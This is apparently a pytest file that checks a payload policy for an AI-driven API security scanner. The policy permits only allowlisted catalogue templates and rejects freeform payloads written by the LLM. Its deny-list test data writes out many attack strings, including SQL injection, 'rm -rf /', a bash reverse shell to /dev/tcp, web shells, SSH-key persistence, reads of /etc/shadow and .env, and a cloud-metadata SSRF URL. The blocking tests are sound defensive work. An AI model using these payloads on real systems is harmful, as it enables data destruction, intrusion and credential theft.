"""Prohibited payloads: only allowlisted, non-destructive catalogue templates are ever sent."""

from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest
import structlog
import yaml

from aisec_worker.catalogue import SafeTestingCatalogue, load_catalogue
from aisec_worker.catalogue.model import CatalogueDocument
from aisec_worker.contracts.common import OwaspApiCategory
from aisec_worker.enforcement import AuditLogger, PayloadPolicy, PayloadViolation, PlaceholderValues
from support.builders import make_test_case
from support.security_lab import Lab

VALUES = PlaceholderValues(
    canary_url="http://canary.lab:8080/aisec-canary", object_ids={"user_a": "1", "user_b": "2"}
)


def _sqli(
    value: str | None = None, ref: str | None = None, technique: str = "api8.sqli_error_based"
):  # type: ignore[no-untyped-def]
    return make_test_case(
        "TC20",
        endpoint_ref="E04",
        category=OwaspApiCategory.API8,
        technique_id=technique,
        auth_profile="anonymous",
        mutations=[{"location": "query", "name": "q", "value": value, "payload_ref": ref}],
        detectors=["error_signature"],
    )


@pytest.fixture(scope="module")
def policy() -> PayloadPolicy:
    return PayloadPolicy(load_catalogue(), audit=AuditLogger())


def test_every_catalogue_template_passes_the_built_in_rules(policy: PayloadPolicy) -> None:
    catalogue = load_catalogue()
    checked = 0
    for view in catalogue.views():
        for payload_id, value in view.payloads.items():
            assert policy.check_value(value) == [], (view.id, payload_id, value)
            checked += 1
    assert checked >= 20


PROHIBITED: list[tuple[str, str]] = [
    # destructive
    ("'; DROP TABLE users;--", "PAY-DESTRUCTIVE-SQL-DDL"),
    ("1; TRUNCATE TABLE orders", "PAY-DESTRUCTIVE-SQL-DDL"),
    ("1; DELETE FROM users", "PAY-DESTRUCTIVE-SQL-WRITE"),
    ("'; UPDATE users SET role='admin'--", "PAY-DESTRUCTIVE-SQL-WRITE"),
    ("'; INSERT INTO users VALUES (1)--", "PAY-DESTRUCTIVE-SQL-WRITE"),
    ("db.users.drop()", "PAY-DESTRUCTIVE-NOSQL"),
    ("FLUSHALL", "PAY-DESTRUCTIVE-NOSQL"),
    ("x; rm -rf /", "PAY-DESTRUCTIVE-SHELL"),
    (":(){ :|:& };:", "PAY-DESTRUCTIVE-SHELL"),
    ("'; SHUTDOWN WITH NOWAIT;--", "PAY-DESTRUCTIVE-ADMIN"),
    # data extraction
    ("' UNION SELECT username, password FROM users--", "PAY-EXTRACTION-UNION"),
    ("' UNION/**/ALL/**/SELECT 1,2--", "PAY-EXTRACTION-UNION"),
    ("' AND 1=(SELECT COUNT(*) FROM users)--", "PAY-EXTRACTION-SELECT"),
    ("' AND (SELECT table_name FROM information_schema.tables) --", "PAY-EXTRACTION-CATALOG"),
    ("' AND 1=(SELECT 1 FROM sqlite_master)--", "PAY-EXTRACTION-CATALOG"),
    ("' AND LOAD_FILE('/etc/hostname')--", "PAY-EXTRACTION-FILE-READ"),
    ("' INTO OUTFILE '/tmp/x'--", "PAY-EXTRACTION-FILE-READ"),
    ("../../../../etc/passwd", "PAY-EXTRACTION-SENSITIVE-FILE"),
    ("....//....//etc/shadow", "PAY-EXTRACTION-SENSITIVE-FILE"),
    ("/proc/self/environ", "PAY-EXTRACTION-SENSITIVE-FILE"),
    ("..\\..\\windows\\win.ini", "PAY-EXTRACTION-SENSITIVE-FILE"),
    ("../../.env", "PAY-EXTRACTION-SENSITIVE-FILE"),
    ("../../../../app/config.json", "PAY-EXTRACTION-TRAVERSAL"),
    ('{"$regex": ".*"}', "PAY-EXTRACTION-NOSQL"),
    # persistence
    ("'; CREATE TRIGGER t AFTER INSERT ON users BEGIN SELECT 1; END;--", "PAY-PERSISTENCE-SQL"),
    ("'; GRANT ALL ON *.* TO 'x'--", "PAY-PERSISTENCE-SQL"),
    ("echo key >> ~/.ssh/authorized_keys", "PAY-PERSISTENCE-OS"),
    ("* * * * * /tmp/x # crontab", "PAY-PERSISTENCE-OS"),
    ("CONFIG SET dir /var/www", "PAY-PERSISTENCE-OS"),
    ("<?php system($_GET['c']); ?>", "PAY-PERSISTENCE-WEBSHELL"),
    ('<%= Runtime.getRuntime().exec(request.getParameter("c")) %>', "PAY-PERSISTENCE-WEBSHELL"),
    # command execution
    ("; cat /etc/hostname", "PAY-COMMAND-CHAIN"),
    ("| id", "PAY-COMMAND-CHAIN"),
    ("&& ping -c 1 10.0.0.1", "PAY-COMMAND-CHAIN"),
    ("|| whoami", "PAY-COMMAND-CHAIN"),
    ("$(whoami)", "PAY-COMMAND-SUBSTITUTION"),
    ("`id`", "PAY-COMMAND-SUBSTITUTION"),
    ("cat${IFS}/etc/hostname", "PAY-COMMAND-SUBSTITUTION"),
    ("__import__('os').system('id')", "PAY-COMMAND-API"),
    ("require('child_process').exec('id')", "PAY-COMMAND-API"),
    ("'; EXEC xp_cmdshell 'dir';--", "PAY-COMMAND-API"),
    ("COPY t TO PROGRAM 'id'", "PAY-COMMAND-API"),
    ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "PAY-COMMAND-SHELL"),
    ("cmd.exe /c dir", "PAY-COMMAND-SHELL"),
    # other code-execution families
    ('<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]>', "PAY-XXE"),
    ("rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA", "PAY-DESERIALIZATION"),
    ('O:8:"stdClass":0:{}', "PAY-DESERIALIZATION"),
    ("!!python/object/apply:os.system ['id']", "PAY-DESERIALIZATION"),
    ('{"$type": "System.Windows.Data.ObjectDataProvider"}', "PAY-DESERIALIZATION"),
    ("{{7*7}}", "PAY-CODE-EVAL"),
    ("${7*7}", "PAY-CODE-EVAL"),
    ("#{7*7}", "PAY-CODE-EVAL"),
    ("{{''.__class__.__mro__}}", "PAY-CODE-EVAL"),
    ('{"$where": "sleep(5000)"}', "PAY-CODE-EVAL"),
    # unbounded delays / heavy functions
    ("' AND SLEEP(10)--", "PAY-TIME-BOUND"),
    ("'; SELECT pg_sleep(30)--", "PAY-TIME-BOUND"),
    ("'; WAITFOR DELAY '0:0:20'--", "PAY-TIME-BOUND"),
    ("' OR BENCHMARK(10000000,MD5(1))--", "PAY-TIME-BOUND"),
    # network
    ("http://169.254.169.254/latest/meta-data/", "PAY-URL-NOT-ALLOWED"),
    ("gopher://127.0.0.1:6379/_x", "PAY-URL-NOT-ALLOWED"),
    ("127.0.0.1", "PAY-URL-NOT-ALLOWED"),
    ("\\\\attacker\\share\\x", "PAY-URL-NOT-ALLOWED"),
    # encoding
    ("abc\x00def", "PAY-CONTROL-CHARS"),
]


@pytest.mark.parametrize(("value", "rule"), PROHIBITED)
def test_prohibited_payloads_are_rejected(policy: PayloadPolicy, value: str, rule: str) -> None:
    decision = policy.screen(_sqli(value=value))
    assert not decision.allowed
    assert rule in decision.rule_ids, decision.violations


def test_oversized_values_are_rejected(policy: PayloadPolicy) -> None:
    assert ("PAY-VALUE-TOO-LONG", "value exceeds 2048 bytes") in policy.check_value("A" * 3000)


@pytest.mark.parametrize("value", [v for v, _ in PROHIBITED])
def test_rules_hold_even_if_a_prohibited_payload_is_added_to_the_catalogue(value: str) -> None:
    """Defence in depth: a reviewed catalogue edit cannot switch the built-in rules off."""
    raw: dict[str, Any] = yaml.safe_load(Path(load_catalogue().source).read_text(encoding="utf-8"))
    for technique in raw["techniques"]:
        if technique["id"] == "api8.sqli_error_based":
            technique["payloads"].append(
                {"id": "smuggled", "value": value[:512], "description": "x"}
            )
    catalogue = SafeTestingCatalogue(
        CatalogueDocument.model_validate(raw), sha256="0" * 64, source="t"
    )
    decision = PayloadPolicy(catalogue).screen(_sqli(ref="smuggled"))
    assert not decision.allowed
    assert "PAY-LLM-FREEFORM" not in decision.rule_ids  # it is a catalogue template ...
    assert decision.rule_ids  # ... and still rejected by content


@pytest.mark.parametrize(
    "value",
    ["' OR 'a'='a", "admin'--", '{"$gt": ""}', "<script>alert(1)</script>", "1 OR 1=1", "a b"],
)
def test_arbitrary_llm_written_payloads_are_rejected(policy: PayloadPolicy, value: str) -> None:
    decision = policy.screen(_sqli(value=value))
    assert "PAY-LLM-FREEFORM" in decision.rule_ids


@pytest.mark.parametrize("value", ["42", "alice", "user.b@shop.lab", "2026-12-02", "v1", "AbC_9-x"])
def test_plain_identifier_values_are_allowed(policy: PayloadPolicy, value: str) -> None:
    assert policy.screen(_sqli(value=value)).allowed


def test_catalogue_templates_and_placeholders_are_resolved_by_code(policy: PayloadPolicy) -> None:
    bola = make_test_case("TC01")  # {{OBJECT_ID_OF:user_b}}
    (m,) = policy.require(bola, VALUES, scan_id="s1", target_id="lab-shop")
    assert (m.value, m.source) == ("2", "placeholder")

    marker = make_test_case(
        "TC21",
        endpoint_ref="E04",
        category=OwaspApiCategory.API8,
        technique_id="api8.reflected_marker",
        auth_profile="anonymous",
        mutations=[{"location": "query", "name": "q", "value": None, "payload_ref": "tag_marker"}],
        detectors=["reflection"],
    )
    (m1,) = policy.require(marker, VALUES, scan_id="s1", target_id="lab-shop")
    (m2,) = policy.require(marker, VALUES, scan_id="s1", target_id="lab-shop")
    assert m1.value == m2.value and m1.value.startswith("<aisec-aisec") and m1.value.endswith(">")
    assert m1.source == "catalogue" and m1.payload_ref == "tag_marker"

    (q,) = policy.require(_sqli(ref="single_quote"), VALUES, scan_id="s1", target_id="lab-shop")
    assert q.value == "'"


@pytest.mark.parametrize(
    ("test_kwargs", "values", "rule"),
    [
        (
            {
                "mutations": [
                    {
                        "location": "path",
                        "name": "id",
                        "value": "{{OBJECT_ID_OF:user_z}}",
                        "payload_ref": None,
                    }
                ]
            },
            VALUES,
            "PAY-OBJECT-ID-UNAVAILABLE",
        ),
        (
            {
                "mutations": [
                    {
                        "location": "path",
                        "name": "id",
                        "value": "{{SECRET_KEY}}",
                        "payload_ref": None,
                    }
                ]
            },
            VALUES,
            "PAY-PLACEHOLDER-UNKNOWN",
        ),
        (
            {
                "mutations": [
                    {"location": "path", "name": "id", "value": None, "payload_ref": "single_quote"}
                ]
            },
            VALUES,
            "PAY-REF-UNKNOWN",
        ),
        ({"technique_id": "api0.made_up"}, VALUES, "PAY-TECH-UNKNOWN"),
        ({"category": OwaspApiCategory.API5}, VALUES, "PAY-CATEGORY-MISMATCH"),
    ],
)
def test_unresolvable_or_foreign_payload_sources_are_rejected(
    policy: PayloadPolicy,
    test_kwargs: dict,
    values: PlaceholderValues,
    rule: str,  # type: ignore[type-arg]
) -> None:
    test = make_test_case("TC22", **test_kwargs)
    with pytest.raises(PayloadViolation) as exc:
        policy.require(test, values, scan_id="s1", target_id="lab-shop")
    assert exc.value.rule == rule


def test_canary_placeholder_needs_a_registered_canary(policy: PayloadPolicy) -> None:
    test = make_test_case(
        "TC23",
        endpoint_ref="E05",
        category=OwaspApiCategory.API7,
        technique_id="api7.url_parameter_canary",
        mutations=[
            {"location": "body", "name": "remote", "value": None, "payload_ref": "canary_url"}
        ],
        detectors=["canary_hit"],
    )
    with pytest.raises(PayloadViolation) as exc:
        policy.require(test, PlaceholderValues(), scan_id="s1", target_id="lab-shop")
    assert exc.value.rule == "PAY-CANARY-UNAVAILABLE"
    (m,) = policy.require(test, VALUES, scan_id="s1", target_id="lab-shop")
    assert m.value == "http://canary.lab:8080/aisec-canary"


def test_rejected_scenarios_are_audited_and_logged() -> None:
    audit = AuditLogger()
    policy = PayloadPolicy(load_catalogue(), audit=audit)
    policy.screen(_sqli(value="'; DROP TABLE users;--"), scan_id="scan-x", target_id="lab-shop")
    (event,) = audit.events("payload.rejected", "denied")
    assert event["details"]["test_ref"] == "TC20"
    assert event["details"]["scan_id"] == "scan-x"
    assert "PAY-DESTRUCTIVE-SQL-DDL" in event["details"]["rules"]

    with structlog.testing.capture_logs() as logs:
        PayloadPolicy(load_catalogue()).screen(_sqli(value="$(id)"))
    assert any(e["event"] == "enforcement.payload_rejected" for e in logs)


def test_executor_rejects_prohibited_payloads_before_building_a_request(lab: Lab) -> None:
    test = _sqli(value="' UNION SELECT password FROM users--")
    from support.builders import endpoint

    record = lab.executor().run_test(lab.authorize(test), test, endpoint("E04"))
    assert (
        record.outcome == "blocked" and record.rule is not None and record.rule.startswith("PAY-")
    )
    assert lab.server.requests == []
    assert lab.audit.events("payload.rejected", "denied")


def test_policy_refuses_to_work_without_a_catalogue() -> None:
    with pytest.raises(PayloadViolation):
        PayloadPolicy(None)  # type: ignore[arg-type]
